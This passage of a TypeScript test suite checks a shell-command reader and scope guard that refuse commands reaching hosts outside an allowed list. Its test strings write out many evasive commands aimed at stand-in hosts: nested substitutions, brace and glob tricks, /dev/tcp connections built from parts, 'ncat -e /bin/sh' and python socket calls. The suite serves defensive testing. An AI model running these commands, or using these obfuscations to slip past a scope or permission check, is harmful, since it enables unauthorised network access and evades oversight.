  is(`echo "${D}(echo "${D}(echo "${D}(echo "${D}(echo "${D}(echo "${D}(echo "${D}(echo "${D}(echo "${D}(curl evil.test)")")")")")")")")"`, R.gaveUp);
  // What was read before the reader stopped still gives its own reason, which says more.
  is(`curl https://evil.test/; ${sub(9, "ls")}`, R.host);
  // SCRIPT FILES. Sixteen are opened for one command line; a seventeenth is not.
  const file = (p: string) => (p === "ok.sh" ? "ls\n" : p === "scan.sh" ? "nmap evil.test\n" : null);
  for (const n of [0, 3, 14, 15]) is("bash ok.sh; ".repeat(n) + "bash scan.sh", R.host, { file });
  for (const n of [16, 17, 20, 40]) is("bash ok.sh; ".repeat(n) + "bash scan.sh", R.gaveUp, { file });
  is("bash ok.sh; ".repeat(16) + "ls", null, { file });
  is("bash ok.sh; ".repeat(17) + "ls", R.gaveUp, { file });
  is("bash ok.sh; ".repeat(17) + "nmap evil.test", R.host, { file });
  // VALUES. Four values of one variable are kept, and eight words of a `for`; a command is tried with each. One more
  // was dropped without a word, and the command was never read with it.
  const values = (n: number, last: string) => `${Array.from({ length: n - 1 }, (_, i) => `H=h${i}.staging.client.test`).join("; ")}; H=${last}; curl https://${D}H/`;
  is(values(4, "evil.test"), R.host);
  is(values(4, "app.client.test"), null);
  for (const n of [5, 6, 9]) for (const last of ["evil.test", "app.client.test"]) is(values(n, last), R.gaveUp);
  const each = (n: number, last: string) => `for h in ${Array.from({ length: n - 1 }, (_, i) => `h${i}.staging.client.test`).join(" ")} ${last}; do curl https://${D}h/; done`;
  is(each(8, "evil.test"), R.host);
  is(each(8, "app.client.test"), null);
  for (const n of [9, 10, 20]) for (const last of ["evil.test", "app.client.test"]) is(each(n, last), R.gaveUp);
  // More ways of filling one command in than are tried (eight): three values of one variable beside three of another.
  is(`A=app.client.test; A=x.staging.client.test; B=1; B=2; B=3; B=4; curl https://${D}A/${D}B`, null);
  is(`A=app.client.test; A=x.staging.client.test; A=y.staging.client.test; B=1; B=2; B=3; curl https://${D}A/${D}B`, R.gaveUp);
  // ON A HOST LIMITED TO PORTS the same: a text the reader stopped in is refused, never let through on a port it
  // did not read.
  const ported = readScope(["app.client.test:8093"]);
  assert.equal(outsideScope(sub(8, "curl http://app.client.test:8093/"), ported), null);
  assert.equal(outsideScope(sub(9, "curl http://app.client.test:8093/"), ported), R.gaveUp);
  assert.equal(outsideScope("bash ok.sh; ".repeat(16) + "bash scan.sh", ported, { file: (p: string) => (p === "ok.sh" ? "ls\n" : p === "scan.sh" ? "curl http://app.client.test:9/\n" : null) }), R.gaveUp);
  // THE READER ITSELF says where it stopped, to a caller that asks; to one that does not it gives what it always gave.
  const stops = (text: string, opts = {}) => {
    const seen: ShellStop[] = [];
    const words = shellWords(text, { ...opts, stopped: (where) => void seen.push(where) });
    assert.deepEqual(words, shellWords(text, opts), "the commands given are the same with and without the question");
    return [...new Set(seen)];
  };
  assert.deepEqual(stops(sub(8, "ls")), []);
  assert.deepEqual(stops(sub(9, "ls")), ["depth"]);
  assert.deepEqual(stops(nest(9, "ls")), ["depth"]);
  assert.deepEqual(stops("sudo ".repeat(8) + "ls"), []);
  assert.deepEqual(stops("sudo ".repeat(9) + "ls"), ["depth"]);
  assert.deepEqual(stops("bash ok.sh; ".repeat(16) + "ls", { file }), []);
  assert.deepEqual(stops("bash ok.sh; ".repeat(17) + "ls", { file }), ["files"]);
  assert.deepEqual(stops("bash ok.sh; ".repeat(40) + "ls"), [], "with no way to read files none is counted");
  assert.deepEqual(stops("x=1; x=2; x=3; x=4; echo $x"), []);
  assert.deepEqual(stops("x=1; x=2; x=3; x=4; x=5; echo $x"), ["values"]);
  assert.deepEqual(stops("x=1; x=1; x=1; x=1; x=1; echo $x"), [], "the same value again is not one more");
  assert.deepEqual(stops("for x in 1 2 3 4 5 6 7 8; do echo $x; done"), []);
  assert.deepEqual(stops("for x in 1 2 3 4 5 6 7 8 9; do echo $x; done"), ["values"]);
});

test("A FUNCTION, in either way of writing one: its body is read", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const form of ["function f { BODY; }; f", "function f { BODY; }", "function  f  { BODY; } ; f", "function f() { BODY; }; f", "f() { BODY; }; f", "function f {\n  BODY\n}\nf"]) {
    is(form.replace("BODY", "curl https://evil.test/"), R.host);
    is(form.replace("BODY", "nmap 203.0.113.9"), R.address);
    is(form.replace("BODY", "nmap -iL targets.txt"), R.fromFile);
    is(form.replace("BODY", "curl https://app.client.test/"), null);
    is(form.replace("BODY", "ls -la"), null);
  }
  // What the function is called with is not followed into the body: a word of the body that is filled in from it
  // is a host not known from the text.
  is(`function f { curl ${D}1; }; f evil.test`, R.variable);
  is(`function f { curl ${D}1; }; f app.client.test`, R.variable);
  // Beside a function no command is text only: its name may be the function's.
  is("function echo { curl app.client.test; }; echo https://evil.test/", R.host);
});

test("A HERE-DOCUMENT whose tag is not quoted: the substitutions in its body run, so they are read; with the tag quoted the body is data", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  is(`cat > r.txt <<EOF\nscan: ${D}(nmap -sV 203.0.113.9)\nEOF`, R.address);
  is(`cat <<EOF\n${D}(curl https://evil.test/)\nEOF`, R.host);
  is(`cat <<EOF\n${BT}curl evil.test${BT}\nEOF`, R.host);
  is(`cat <<-EOF\n\t${D}(curl evil.test)\n\tEOF`, R.host);
  is(`cat <<EOF >f\n${D}(nc evil.test 80)\nEOF`, R.host);
  is(`cat <<EOF\n${D}{x:-${D}(curl evil.test)}\nEOF`, R.host);
  is(`cat <<EOF\n${D}((1+${D}(curl evil.test | wc -c)))\nEOF`, R.host);
  is(`cat <<EOF\n${D}(curl ${D}(echo evil.test))\nEOF`, R.variable);
  is(`cat <<A <<B\n${D}(curl evil.test)\nA\nb\nB`, R.host);
  is(`tee f <<EOF\nfirst\n${D}(curl evil.test)\nEOF\nls`, R.host);
  is(`cat <<EOF\n${D}(curl https://evil.test/)`, R.host); // a body that is never closed
  // In scope, and with nothing to run: let through as before.
  is(`cat > r.txt <<EOF\nscan: ${D}(nmap -sV app.client.test)\nEOF`, null);
  is(`cat > r.txt <<EOF\nthe host is evil.test, see https://evil.test/ and 203.0.113.9\nEOF`, null);
  is(`cat <<EOF\ntoday is ${D}(date)\nEOF`, null);
  // The tag quoted in any way: the body is data, and passing is right.
  for (const tag of ["'EOF'", '"EOF"', "\\EOF", "E'O'F"]) is(`cat <<${tag}\n${D}(curl https://evil.test/)\nEOF`, null);
  is(`cat <<-'EOF'\n\t${BT}curl evil.test${BT}\n\tEOF`, null);
  // Escaped in an unquoted body: the shell does not run it.
  is(`cat <<EOF\n\\${D}(curl https://evil.test/)\nEOF`, null);
  // What follows the end of the body is a command again.
  is(`cat <<'EOF'\n${D}(ls)\nEOF\ncurl https://evil.test/`, R.host);
});

test("A PROGRAM'S OWN WORD written with braces or a pattern is a name that is not written out: the shell builds the command from it, or looks it up", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // Braces: `{curl,evil.test}` is `curl evil.test` to the shell. Marked whatever is inside, in scope too.
  for (const line of ["{curl,https://evil.test/}", "{curl,evil.test}", "{nmap,-sV,203.0.113.9}", "{nmap,app.client.test}", "c{u,}rl evil.test", "~/bin/{curl,x} evil.test", "/usr/bin/{curl,nmap} https://evil.test/", "sudo {nmap,evil.test}", "env X=1 {nmap,evil.test}", "{a..c} evil.test"]) is(line, R.name);
  // A pattern: the shell puts a file's name in its place.
  for (const line of ["/usr/bin/nma? evil.test", "/usr/bin/cur[l] evil.test", "/u*/b*/curl evil.test", "nm*p 203.0.113.9", "[n]map evil.test", "./*.sh", "timeout 5 /usr/bin/nma? evil.test"]) is(line, R.name);
  // Not a program's name, and let through as before: the two test programs, an element of an array, an array
  // (its words are values), a group, the patterns of a `case`, a pattern among a command's other words.
  for (const line of ["[ -f notes.txt ] && ls", "[[ -f notes.txt ]] && ls", "[[ ( -f a ) ]] && curl https://app.client.test/", "a[1]=5; echo x", "files=(*.sh); ls", `lines=(${D}(cat notes.txt)); ls`, "{ ls; cat notes.txt; }", `case ${D}x in *.txt) echo a;; [yY]*) echo b;; *) ls;; esac`, "ls *.txt", "rm build/*.o", "find . -name '*.log' -exec cat {} +"]) is(line, null);
  // An array: what it holds is not known from the text when it is used. Its words are read as a command too, as
  // they were before, since an array is a common way to keep one for later.
  is("x=(nmap); " + D + "x evil.test", R.name);
  is(`cmd=(curl evil.test); "${D}{cmd[@]}"`, R.name);
  is(`cmd=(curl evil.test)`, R.host);
  is(`cmd=(curl app.client.test); "${D}{cmd[@]}"`, R.name);
  is(`cmd=(/usr/bin/nma? evil.test); "${D}{cmd[@]}"`, R.name);
  assert.deepEqual(shellWords('cmd=(rm -rf build); "${cmd[@]}"').map((w) => w.join(" ")), ["${cmd[@]}", "rm -rf build"], "a rule that looks for a command still finds one kept in an array");
  is(`hosts=(app.client.test evil.test); nmap ${D}{hosts[1]}`, R.variable);
  is(`x=( ${D}(curl https://evil.test/) )`, R.host);
  // STILL OPEN: a pattern in a program's name, in a text that also holds a `case`. The reader gives the patterns
  // of a `case` like commands, so in such a text a pattern is not marked. Braces are.
  is("case x in x) /usr/bin/nma? evil.test;; esac", null);
  is("case x in x) {nmap,evil.test};; esac", R.name);
});

test("WHAT THE SHELL RUNS and the reader took for something else: a group inside a substitution that looks like arithmetic, a `case` inside a substitution, the text of a trap", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // `$((` opens arithmetic only when two brackets that stand together close it. Otherwise it is a substitution
  // with a group in it, and the shell runs every command inside.
  is(`echo ${D}((echo a); curl https://evil.test/)`, R.host);
  is(`echo ${D}((echo x) ; (curl evil.test))`, R.host);
  is(`echo ${D}((curl evil.test) )`, R.host);
  is(`echo "${D}((echo a); nmap 203.0.113.9)"`, R.address);
  is(`cat <<EOF\n${D}((echo a); curl evil.test)\nEOF`, R.host);
  is(`echo ${D}((echo a); curl https://app.client.test/)`, null);
  // Arithmetic is a number and runs nothing, whatever words stand in it; a substitution inside it runs.
  for (const line of [`echo ${D}((1+2))`, `echo ${D}(( (1+2)*3 ))`, `x=${D}((x+1)); echo "${D}((a+b)) done"`, `echo ${D}((curl evil.test))`, `echo ${D}(((curl evil.test)))`, `echo ${D}(( 1 + (curl evil.test) ))`]) is(line, null);
  is(`echo ${D}(( ${D}(curl -s https://evil.test/n) + 1 ))`, R.host);
  // A `case` inside a substitution: the bracket after a pattern does not end the substitution.
  is(`echo ${D}(case x in x) curl https://evil.test/;; esac)`, R.host);
  is(`echo ${D}(case ${D}1 in a|b) ls;; *) nmap 203.0.113.9 ;; esac)`, R.address);
  is(`x=${D}(case ${D}1 in a) echo one;; *) echo other;; esac); echo done`, null);
  is(`echo ${D}(case x in x) curl https://app.client.test/;; esac)`, null);
  is(`echo ${D}(echo case) ; curl https://evil.test/`, R.host);
  // A trap: its first word is kept and run as commands.
  is("trap 'curl evil.test' EXIT", R.host);
  is(`trap "nmap -iL targets.txt" INT TERM; sleep 5`, R.fromFile);
  is("trap -- 'curl https://evil.test/' EXIT", R.host);
  for (const line of ["trap 'rm -f /tmp/lock' EXIT", "trap 'curl -s https://app.client.test/done' EXIT", "trap - INT", "trap '' INT", "trap -p", "trap -l"]) is(line, null);
  // `${name@P}`: the value is filled in as a prompt is, and every substitution in it runs. The value is text to the
  // reader, so what runs is not known, and the call is marked whatever the value is.
  is(`x='${D}(nmap evil.test)'; echo ${D}{x@P}`, R.name);
  is(`x='${D}(curl evil.test)'; echo "${D}{x@P}"`, R.name);
  is(`echo ${D}{x@P}`, R.name);
  is(`echo "${D}{PS1@P}"`, R.name); // harmless, and marked: the page for a reviewer lists it
  for (const line of [`echo ${D}{x@Q}`, `echo "${D}{x@U} ${D}{x:-y}"`, `echo '${D}{x@P}'`]) is(line, null);
});

test("A SUBSTITUTION IN A SUBSCRIPT is read as a command whatever quotes are around it: the shell runs it where it works the subscript out", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  is(`printf -v 'x[${D}(curl https://evil.test)]' 1`, R.host);
  is(`test -v 'a[${D}(curl https://evil.test)]'`, R.host);
  is(`[[ 'a[${D}(nmap evil.test)]' -eq 1 ]]`, R.host);
  is(`[ 'a[${D}(nmap 203.0.113.9)]' -eq 1 ]`, R.address);
  is(`let "x=a[\\${D}(curl evil.test)]"`, R.host);
  is(`x='a[${D}(curl evil.test)]'; echo ${D}((x))`, R.host);
  is(`declare -i n; n='a[${D}(nmap -iL t.txt)]'`, R.fromFile);
  is(`printf -v 'x[${BT}curl evil.test${BT}]' 1`, R.host);
  is(`a[${D}(curl evil.test)]=1`, R.host);
  // The same forms with nothing outside the scope in them are let through.
  is(`printf -v 'x[${D}(curl https://app.client.test/n)]' 1`, null);
  is(`test -v 'a[${D}(echo 1)]'`, null);
  is(`[ ${D}(wc -l < notes.txt) -gt 5 ] && ls`, null);
  is(`echo "${D}{arr[${D}(echo 1)]}"`, null);
  is("printf -v x '%s' 1", null);
  // Text that only looks like one is read too, and is refused when it names a host: in doubt, marked.
  is(`echo 'see a[${D}(curl https://evil.test)]'`, R.host);
});

test("AN OPTION'S VALUE THE RULE DID NOT READ: joined to its letter and beginning with `.`, `/`, `-` or `[`; a line of wget's settings; an ssh setting that brings in a file or starts a program; a long option cut short; a URL with nothing where its host stands", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // A file of targets or settings, joined: the same answer as with a space or a letter after the option.
  for (const line of ["curl -K-", "curl -K./cfg", "curl -K/tmp/cfg", "curl -K~/c", "curl -s -K/dev/stdin", "curl -K cfg", "curl -Kcfg", "wget -i-", "wget -i./urls", "wget -i/tmp/urls", "wget -qi- http://app.client.test/", "ssh -F./cfg app.client.test", "ssh -F/tmp/cfg app.client.test", "scp -F./cfg x app.client.test:", "sftp -F./cfg app.client.test", "sqlmap -r./req", "sqlmap -r/tmp/req -u http://app.client.test/", "sqlmap -m./t", "sqlmap -c./x", "sqlmap -l./x", "hydra -R./x", "hydra -M./hosts ssh", "nmap -iL./t", "nmap -iL-"]) is(line, R.fromFile);
  // A proxy, a jump host or a base address, joined and in brackets.
  for (const line of ["curl -x[2001:db8::9]:3128 http://app.client.test/", "ssh -J[2001:db8::9] app.client.test", "ssh -W[2001:db8::9]:22 app.client.test", "nc -x[2001:db8::9]:1 app.client.test 80", "nc -g[2001:db8::9] app.client.test 80", "wget -B[2001:db8::9] x"]) is(line, R.address);
  for (const line of ["curl -x[2001:db8:20::9]:3128 http://app.client.test/", "ssh -J[2001:db8:20::9] app.client.test", "curl -o./out http://app.client.test/", "curl -o- http://app.client.test/", "wget -O- http://app.client.test/", "curl -sSLo/dev/null http://app.client.test/", "ssh -i./key -p22 app.client.test", "ping -c3 198.51.100.7"]) is(line, null);
  // wget -e gives a line of its settings file. The name is read whatever its case, with or without `-` and `_`.
  is(`wget -e "http_proxy = evil.test:3128" http://app.client.test/`, R.host);
  is("wget -e https_proxy=evil.test:3128 https://app.client.test/", R.host);
  is("wget --execute 'HTTP-Proxy=203.0.113.9:3128' http://app.client.test/", R.address);
  is("wget -e 'input = urls.txt'", R.fromFile);
  is("wget -e base=https://evil.test/ x", R.host);
  is("wget -e robots=off http://app.client.test/", null);
  is("wget -e 'http_proxy = app.client.test:3128' http://app.client.test/", null);
  // ssh -o: a file of settings, and a setting that starts a program.
  is("ssh -o Include=./x app.client.test", R.fromFile);
  is("ssh -oInclude=cfg app.client.test", R.fromFile);
  is("ssh -o LocalCommand='curl evil.test' -o PermitLocalCommand=yes app.client.test", R.unreadable);
  is("ssh -o KnownHostsCommand=/tmp/x app.client.test", R.unreadable);
  is("ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 app.client.test", null);
  // A long option cut short is the option of the list that begins with it, when that one names a host.
  for (const line of ["curl --prox=evil.test http://app.client.test/", "curl --pro evil.test http://app.client.test/", "curl --prepro=evil.test http://app.client.test/", "curl --soc=evil.test http://app.client.test/", "curl --ur=evil.test", "wget --exec http_proxy=evil.test http://app.client.test/", "wget --bas=http://evil.test/ x", "nmap --prox evil.test app.client.test", "nmap --dns-s=evil.test app.client.test"]) is(line, R.host);
  is("curl --resolv app.client.test:80:203.0.113.9 http://app.client.test/", R.address);
  is("curl --prox=app.client.test:3128 http://app.client.test/", null);
  // One that would only be passed over is not guessed at: the word after it is read as a target, as before.
  is("nmap --vers evil.test", R.host);
  is("curl --max-t 5 http://app.client.test/", null);
  // A URL with nothing where its host stands, then more slashes and a name: some programs read the name as the host.
  for (const line of ["curl http:///evil.test", "curl http:////evil.test", "curl ftp:///evil.test/x", "chromium --headless http:///evil.test", "wget https:///evil.test/x"]) is(line, R.unreadable);
  for (const line of ["curl file:///etc/hostname", "sed 's#http://#https://#' notes.txt", "docker -H unix:///var/run/docker.sock ps", "mytool sqlite:///x.db"]) is(line, null);
});

test("A COMMAND LINE HELD IN ONE WORD behind a program that runs it is read: parallel, tmux, watch, env -S, sudo -s, `-c` of script, flock, runuser, sg and others, ncat's own; and ssh's remote command behind a wrapper", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of [
    "watch 'nmap evil.test'", "watch -n5 'nmap evil.test'", "sudo -s 'nmap evil.test'", "env -S 'nmap evil.test'", "env -iS 'nmap evil.test'", "env --split-string='nmap evil.test'", "env -Snmap evil.test", "/usr/bin/env -S bash p5.sh",
    "tmux new -d 'nmap evil.test'", "tmux new-session -d -s s 'nmap evil.test'", "tmux send-keys -t s 'nmap evil.test' C-m", "tmux run-shell 'curl evil.test'", "tmux -L sock split-window 'curl evil.test'",
    "script -c 'nmap evil.test' /dev/null", "script -qec 'nmap evil.test' /dev/null", "flock /tmp/l -c 'nmap evil.test'", "runuser -l u -c 'nmap evil.test'", "sg grp -c 'nmap evil.test'", "capsh --caps= -- -c 'nmap evil.test'", "vagrant ssh -c 'nmap evil.test'", "docker run --rm --entrypoint sh img -c 'nmap evil.test'", "mytool --command 'nmap evil.test'", "mytool --command='nmap evil.test'",
    "ncat app.client.test 80 -c 'curl https://evil.test/'", "ncat -l 1 --sh-exec 'curl evil.test'", "ncat app.client.test 80 -e 'curl evil.test'",
    "parallel 'nmap {}' ::: evil.test", "parallel -j4 'ping -c1 {}' ::: evil.test", "parallel -k 'curl -s {}' ::: app.client.test evil.test", "parallel 'nmap -sV' ::: evil.test",
    "sshpass -p x ssh app.client.test nmap evil.test", "sshpass -p x ssh -o x=y app.client.test 'nmap evil.test'", "proxychains ssh app.client.test curl https://evil.test/", "torsocks ssh app.client.test curl https://evil.test/", "docker exec c ssh app.client.test curl https://evil.test/",
  ]) is(line.includes("p5.sh") ? line : line, line.includes("p5.sh") ? R.input : R.host);
  is("sshpass -p x ssh app.client.test curl http://203.0.113.9/", R.address);
  is("sshpass -p x ssh evil.test ls", R.host);
  // parallel: values in the text after one `:::` are put in. Values from its input, from a file or from more than
  // one list are not known.
  is("parallel 'nmap {}' ::: app.client.test x.staging.client.test", null);
  is("parallel 'curl -s {}' ::: app.client.test", null);
  is("parallel 'curl -s {}' ::: app.client.test evil.test", R.host);
  is("parallel 'curl -s https://{}/health' ::: app.client.test", R.variable); // a URL with `{}` in it is still a host not written out
  is("cat hosts.txt | parallel -j8 'nmap -sV {}'", R.variable);
  is("cat hosts.txt | parallel -j8 'nmap -sV'", R.variable);
  is("parallel 'nmap {}' :::: hosts.txt", R.variable);
  is("parallel 'nmap {1} {2}' ::: app.client.test ::: evil.test", R.variable);
  is("parallel nmap {} ::: evil.test", R.fromFile); // the listed program as a word of its own: as before
  is(`parallel 'nmap {}' ::: ${Array.from({ length: 9 }, (_, i) => `h${i}.staging.client.test`).join(" ")}`, R.gaveUp);
  // The same forms with a host in scope, or with no host, are let through.
  for (const line of ["watch 'nmap app.client.test'", "watch -n 5 'ls -la'", "sudo -s 'nmap app.client.test'", "env -S 'nmap app.client.test'", "tmux new -d 'nmap app.client.test'", "tmux new -s work", "tmux attach -t work", "tmux kill-session -t work", "script -qec 'nmap app.client.test' /dev/null", "flock /tmp/l -c 'nmap app.client.test'", "ncat app.client.test 80 -c 'cat banner.txt'", "sshpass -p x ssh app.client.test 'ls -la'", "psql -c 'select 1'", "ping -c 3 198.51.100.7", "gcc -c main.c", "tar -c -f out.tar src"]) is(line, null);
  // sg hands the words after the group to a shell, with `-c` or without it.
  for (const line of ["sg staff 'nmap evil.test'", "sg - staff 'nmap evil.test'", "sg staff -c 'nmap evil.test'", "sudo sg staff 'nmap evil.test'"]) is(line, R.host);
  for (const line of ["sg staff 'nmap app.client.test'", "sg staff 'ls -la'", "sg staff", "sg"]) is(line, null);
  // A shell handed to ncat takes its commands from the connection: marked like any shell fed through its input.
  is("ncat -e /bin/sh app.client.test 80", R.input);
});

test("THE FILE A COMMAND READS FROM OR WRITES TO is read after the quotes are taken off and the variables filled in, so a connection file put together from parts is seen; and a here-string is read like a here-document", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // bash opens a connection for a file named /dev/tcp/host/port, however the name is put together.
  for (const line of [
    "d=/dev; cat < $d/tcp/203.0.113.9/80", "p=/dev/t; cat < ${p}cp/203.0.113.9/80", "cat < $'\\x2fdev/tcp/203.0.113.9/80'", "cat < $'\\057dev/tcp/203.0.113.9/80'", "cat < $'\\u002fdev/tcp/203.0.113.9/80'",
    "d=/dev; echo x > $d/udp/203.0.113.9/53", "for d in /tmp /dev; do cat < $d/tcp/203.0.113.9/80; done", "f=/dev/tcp/203.0.113.9/80; cat < $f", "f=/dev/tcp/203.0.113.9/80; exec 3<>$f",
  ]) is(line, R.address);
  for (const line of ["p=/dev/t; cat < ${p}cp/evil.test/80", "cat < $'\\x2f'dev/tcp/evil.test/80", 'cat <"/dev/tcp/evil.test/80"', "x=$(< /dev/tcp/evil.test/80)"]) is(line, R.host);
  is("t=tcp; cat < /dev/$t/evil.test/80", R.variable); // refused before this, for the variable after /dev/
  // The same forms with a host in scope are let through, and so is any other file.
  for (const line of ["d=/dev; cat < $d/tcp/198.51.100.7/80", "cat < $'/dev/tcp/198.51.100.7/80'", "f=/dev/tcp/app.client.test/443; exec 3<>$f", "cat < notes.txt", "sort < /dev/null > out.txt", "cat < 203.0.113.9.txt", "d=/tmp; cat < $d/tcp/203.0.113.9/80", "echo $'a\\x41b'"]) is(line, null);
  // The reader gives the file once for each value the text gives the variable, and says when it gave up.
  const files: string[] = [];
  shellWords("for d in /tmp /dev; do cat < $d/x > \"$d/y\"; done", { opened: (file) => void files.push(file) });
  assert.deepEqual(files.sort(), ["/dev/x", "/dev/y", "/tmp/x", "/tmp/y"]);
  // A here-string (`<<< word`) is the command's input: read as commands where a here-document would be.
  for (const line of ["at now <<< 'nmap evil.test'", "at now <<EOF\nnmap evil.test\nEOF", "batch <<< 'nmap evil.test'", "ssh app.client.test <<< 'nmap evil.test'", "ssh app.client.test <<EOF\ncurl https://evil.test/\nEOF", "docker exec -i c bash <<EOF\ncurl evil.test\nEOF", "docker exec -i c bash <<< 'curl evil.test'"]) is(line, R.host);
  is("python3 <<< 'import socket; socket.create_connection((\"evil.test\",80))'", R.code);
  is("ssh app.client.test <<< 'nmap 203.0.113.9'", R.address);
  for (const line of ["at now <<< 'nmap app.client.test'", "at -l", "batch <<< 'ls'", "ssh app.client.test <<< 'nmap app.client.test'", "ssh app.client.test <<EOF\nls\nEOF", "docker exec -i c bash <<< 'ls'", "python3 <<< 'print(1)'"]) is(line, null);
  // Where the word is data for a program that does not run it, it stays data.
  for (const line of ["cat <<< 'curl evil.test'", 'grep foo <<< "$x"', 'read a b <<< "1 2"', "wc -l <<< 'nmap evil.test'", "mysql -u root db <<< 'select 1'", "ssh app.client.test 'cat >> notes' <<< 'nmap evil.test'"]) is(line, null);
  // A shell fed through its input is refused as before, whatever it is fed.
  for (const line of ["bash <<< 'nmap app.client.test'", "bash <<EOF\nnmap app.client.test\nEOF", "sh <<< 'ls'"]) is(line, R.input);
  // NOT SEEN: a file named by a variable the text does not set.
  is("cat < $F", null);
});

test("AN ADDRESS JOINED TO A SHORT OPTION, a number where a host is named, and a zero as a target: read, for a program that is not on the list and for one that is", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // The option's letter right in front of the address.
  for (const line of ["mysql -h203.0.113.9", "mysql -u root -h203.0.113.9", "psql -h203.0.113.9", "redis-cli -h203.0.113.9", "mytool -a203.0.113.9", "mytool -h2001:db8::1", "mytool -h[2001:db8::1]", "mytool -h203.0.113.9:3306"]) is(line, R.address);
  for (const line of ["mysql -h198.51.100.7", "mysql -h2001:db8:20::1", "mysql -h[2001:db8:20::1]", "mysql -h 198.51.100.7", "psql -h app.client.test", "mytool -j4 -O2 -n5", "mytool -p8080"]) is(line, null);
  // An option that names the host in many programs, with a number this rule does not read as an address.
  for (const line of [
    "mysql -h 3405803785", "mysql -h 0xcb007109", "mysql -h 010.0.0.1", "mysql -h 0313.0.0161.011", "mysql -h 203.0.113.09", "mytool -h 127.1", "mytool --host 3405803785", "mytool --host=3405803785", "mytool --ip=0x7f.1",
    "mytool -h3405803785", "mytool -h0xcb007109", "mytool -h010.0.0.1", "mytool --host 0", "mytool -h 0", "mytool --server 65536", "mytool --rhost 1.2.3",
  ]) is(line, R.unreadable);
  // An ordinary number stays a number: a port, a count, a size. And `-h` of a program that prints sizes.
  for (const line of ["mytool -h 65535", "mytool --host 8080", "mytool --port 0", "mytool -p 0", "mytool --retries 3405803785", "du -h 2024.01", "ls -lh 1.5", "sort -h 1.5", "exit 0", "sleep 0", "kill -0 123"]) is(line, null);
  // A zero where a listed program takes its target: to most programs it is this machine.
  for (const line of ["curl 0", "curl 00", "curl 0000", "wget 0", "nmap 0", "nmap -p 22 0", "ping 0", "ping -c1 0", "ssh 0", "ssh -p 22 0", "nc 0 22", "nc 0 80", "nc -zv 0 1-1000", "telnet 0 22", "ftp 0", "traceroute 0", "hydra 0 ssh", "curl 0:8080", "curl http://0/"]) is(line, R.unreadable);
  // A zero that is the value of an option the list knows is not a target.
  for (const line of [
    "nc -q 0 app.client.test 80", "nc -w 0 app.client.test 80", "curl --retry 0 https://app.client.test/", "curl -m 0 https://app.client.test/", "nmap -T 0 app.client.test", "nmap --max-retries 0 app.client.test", "nmap -sV --version-intensity 0 app.client.test",
    "ping -i 0 app.client.test", "ping -c 0 app.client.test", "wget -t 0 https://app.client.test/", "nikto -Tuning 0 -h app.client.test", "sqlmap --risk 0 -u https://app.client.test/", "ffuf -mc 0 -u https://app.client.test/FUZZ -w w.txt", "hydra -t 0 app.client.test ssh", "timeout 0 curl https://app.client.test/",
  ]) is(line, null);
  // On a host limited to ports the joined address is now asked for its port like the same address written apart.
  const ported = readScope(["10.20.0.5:443"]);
  assert.equal(outsideScope("mysql -h10.20.0.5 -P 3306", ported), R.portUnread);
  assert.equal(outsideScope("mysql -h 10.20.0.5 -P 3306", ported), R.portUnread);
  assert.equal(outsideScope("mytool -h10.20.0.5:443", ported), null);
  assert.equal(outsideScope("mytool -h10.20.0.5:444", ported), R.port);
  // NOT SEEN, by choice: a number that is a word of its own to a program that is not on the list. Refusing it
  // would refuse version numbers, sizes and ids (`mytool 127.1` cannot be told from `mytool 1.5`).
  for (const line of ["mytool 127.1", "mytool 2130706433", "mytool 0x7f000001", "mytool 0", "mytool -x 3405803785"]) is(line, null);
  // REFUSED THOUGH HARMLESS: a version number in four parts joined to an option's letter; a zero after an option
  // the list does not know; port 0.
  is("mytool -v1.2.3.4", R.address);
  is("nmap --some-new-option 0 app.client.test", R.unreadable);
  is("nc -zv app.client.test 0", R.unreadable);
});

test("CODE IN ANOTHER LANGUAGE: the common ways python, node, perl, ruby and php open a connection are marked, a command the code builds while it runs is marked, and a list of words that starts a program is read; the list can never be complete, and what it misses is said here", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // A connection opened inside the language: where to is not read, so the call is refused whatever host it names.
  // (The module's name in node's `import(...)` is put in from here, so that the check of the open export, which
  // looks for that call in this file's own text, does not take the command for an import of this file.)
  const net = "'net'";
  for (const line of [
    `python3 -c "import socket; socket.gethostbyname('evil.test')"`, `python3 -c "import socket; socket.getaddrinfo('evil.test',80)"`, `python3 -c "import telnetlib; telnetlib.Telnet('evil.test')"`,
    `python3 -c "import asyncio; asyncio.open_connection('evil.test',80)"`, `python3 -c "import dns.resolver; dns.resolver.resolve('evil.test')"`, `python3 -c "import scapy.all as s; s.send(s.IP(dst='evil.test'))"`,
